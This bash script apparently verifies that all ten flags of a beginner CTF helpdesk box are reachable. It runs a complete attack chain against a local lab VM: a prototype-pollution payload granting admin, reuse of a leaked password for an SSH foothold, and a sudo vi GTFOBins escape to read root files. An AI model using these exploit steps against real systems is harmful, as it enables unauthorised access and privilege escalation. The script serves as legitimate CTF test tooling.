#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2212
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
OPS_PASSWORD="Triage-Escalate-99!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'domainzero-beginner-helpdesk:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1-3: plain recon =="
F1=$(SSH "curl -s http://localhost:5000/" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
F2=$(SSH "curl -s http://localhost:5000/tickets/1" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"
F3=$(SSH "curl -s http://localhost:5000/CHANGELOG.md" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Flag 4: the vulnerable merge endpoint, confirmed with a benign payload =="
F4=$(SSH "curl -s -X POST http://localhost:5000/api/profile -d '{\"a\":1}'" | python3 -c "import sys,json; print(json.load(sys.stdin)['flag4'])")
check 4 "$F4"

echo "== Flag 5: the real prototype-pollution exploit -- poison Object.prototype.isAdmin =="
SSH "curl -s -X POST http://localhost:5000/api/profile -d '{\"__proto__\":{\"isAdmin\":true}}'" >/dev/null
F5=$(SSH "curl -s http://localhost:5000/api/whoami" | python3 -c "import sys,json; d=json.load(sys.stdin); assert d['isAdmin'] is True, d; print(d['flag5'])")
check 5 "$F5"

echo "== Flag 6: the admin-only endpoint, now reachable via the same pollution =="
RESP=$(SSH "curl -s http://localhost:5000/api/admin/users")
F6=$(echo "$RESP" | python3 -c "import sys,json; print(json.load(sys.stdin)['flag6'])")
check 6 "$F6"
echo "$RESP" | grep -q "$OPS_PASSWORD" || { echo "leaked ops-triage password not found in admin response" >&2; exit 1; }

echo "== Flag 7-8: SSH foothold with the leaked credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$OPS_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops-triage@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$OPS_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops-triage@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9-10: 'vi' GTFOBins escape to a real root shell =="
# vi's own GTFOBins entry: -c lets you run an ex command non-interactively,
# ':!<shell cmd>' shells out, ':qa!' quits without needing a real pty.
F9=$(SSH "sshpass -p '$OPS_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops-triage@localhost \"sudo vi -es -c ':silent !cat /var/log/helpdesk-admin.log > /tmp/vi_out.txt' -c ':qa!' /dev/null; cat /tmp/vi_out.txt\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"
F10=$(SSH "sshpass -p '$OPS_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null ops-triage@localhost \"sudo vi -es -c ':silent !cat /root/root.txt > /tmp/vi_out2.txt' -c ':qa!' /dev/null; cat /tmp/vi_out2.txt\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
